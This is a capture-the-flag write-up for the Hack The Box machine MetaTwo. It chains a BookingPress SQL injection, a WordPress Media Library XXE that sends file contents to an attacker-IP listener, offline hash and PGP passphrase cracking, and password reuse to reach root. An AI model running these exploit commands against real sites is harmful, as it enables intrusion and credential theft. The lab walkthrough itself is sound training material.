# HTB: MetaTwo write-up

- **OS:** Linux
- **Difficulty:** Easy
- **Flags:** user `[REDACTED-USER-FLAG]` · root `[REDACTED-ROOT-FLAG]`

---

A WordPress site runs BookingPress 1.0.10, which has an unauthenticated SQL injection (CVE-2022-0739). Dumping the database gives two password hashes, and the one for `manager` cracks. That account can upload media, which is enough for the XXE in the WordPress Media Library (CVE-2021-29447) and arbitrary file read. `wp-config.php` holds FTP credentials, and a PHP mail script on the FTP server holds the password for `jnelson`, which also works over SSH. In that user's home there is a passpie password store: I crack the passphrase of its PGP key, export the store, and get the root password.

Flags and credentials are redacted as `[REDACTED-...]`.

---

## Recon

### Port scan

Full port sweep with naabu, then nmap against the open ports:

```bash
naabu -host 10.129.4.228 -p -
nmap -sC -sV -p 21,22,80 10.129.4.228
```

```
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http   -> metapress.htb
```

The nmap scan of port 80 gives the hostname. Add `metapress.htb` to `/etc/hosts`.

### Web: WordPress

Directory fuzzing finds `robots.txt`, which points to `/wp-admin`, so this is WordPress. Next step is enumerating it with WPScan:

```bash
wpscan --url http://metapress.htb --enumerate p
```

| component | issue | needs |
|---|---|---|
| BookingPress 1.0.10 (plugin) | CVE-2022-0739, SQL injection | nothing, unauthenticated |
| Media Library (WordPress core) | CVE-2021-29447, XXE | an account that can upload files |

The second one is no use without a session. The first one is the way in.

---

## Foothold

### SQL injection in BookingPress (CVE-2022-0739)

BookingPress before 1.0.11 puts POST data into a SQL query without sanitizing it, in the `bookingpress_front_get_category_services` AJAX action. That action is available to unauthenticated users. I used [this PoC](https://github.com/viardant/CVE-2022-0739), which takes the nonce from the public booking page and dumps the whole database:

```bash
python booking-sqlinjector.py -u http://metapress.htb -nu http://metapress.htb/events/ -a -o db_dump
```

The `wp_users` table has two users:

```
manager : [REDACTED-MANAGER-HASH]
admin   : [REDACTED-ADMIN-HASH]
```

The `$P$` prefix means phpass, the WordPress format. John cracks the one for `manager`:

```bash
john --format=phpass --wordlist=rockyou.txt hashes.txt
# -> manager : [REDACTED-MANAGER-PASSWORD]
```

Those credentials log in to `/wp-admin`.

### XXE in the Media Library (CVE-2021-29447)

With a session, the second CVE becomes usable. On PHP 8, vulnerable WordPress versions parse the XML metadata of uploaded media with external entities enabled, so a crafted file makes the server read local files and send them back to the attacker. I used [this PoC](https://github.com/magicrc/CVE-2021-29447), which logs in, uploads the file and catches the callback:

```bash
python3 ./CVE-2021-29447.py --lhost <ATTACKER-IP> --lport 8080 \
  --target http://metapress.htb --user manager --password '[REDACTED-MANAGER-PASSWORD]' \
  --file <WP-ROOT>/wp-config.php
```

`wp-config.php` contains the database credentials and a set of FTP credentials:

```
FTP user = metapress.htb
FTP pass = [REDACTED-FTP-PASSWORD]
```

### FTP to SSH as jnelson

```bash
ftp metapress.htb    # user: metapress.htb
```

Among the files there is `send_email.php`, with hardcoded mail credentials:

```
jnelson@metapress.htb : [REDACTED-JNELSON-PASSWORD]
```

The password is reused for the system account:

```bash
ssh jnelson@metapress.htb
```

```
user.txt -> [REDACTED-USER-FLAG]
```

---

## Privilege escalation

### jnelson -> root (passpie)

Enumerating files as `jnelson` turns up a passpie folder. passpie is a command-line password manager that encrypts its entries with a PGP key, and the store includes a `.keys` file with that key. The key is protected by a passphrase, so I copy the file to my machine and crack it offline:

```bash
# on attacker, with .keys copied over
gpg2john .keys > passpie.hash
john --format=gpg --wordlist=rockyou.txt passpie.hash
# -> [REDACTED-PASSPIE-PASSPHRASE]
```

With the passphrase, export the store in plain text:

```bash
# on target, as jnelson
passpie export /tmp/passpie.txt    # asks for the passphrase
cat /tmp/passpie.txt
# -> root : [REDACTED-ROOT-PASSWORD]
```

Then switch user:

```bash
su -
cat /root/root.txt
```

```
root.txt -> [REDACTED-ROOT-FLAG]
```

---

## Attack chain

```
Unauthenticated SQLi in BookingPress 1.0.10 (CVE-2022-0739)
  -> wp_users hashes -> manager password cracked
  -> wp-admin as manager
  -> XXE in the Media Library (CVE-2021-29447) -> read wp-config.php
  -> FTP credentials -> send_email.php
  -> jnelson password reused over SSH -> user.txt
  -> passpie .keys -> PGP passphrase cracked -> store exported
  -> root password -> su -> root.txt
```

Two outdated components open the door, and credentials do the rest: a weak WordPress password, plaintext secrets in `wp-config.php` and `send_email.php`, a mail password reused for SSH, and a password store holding the root password behind a weak passphrase.
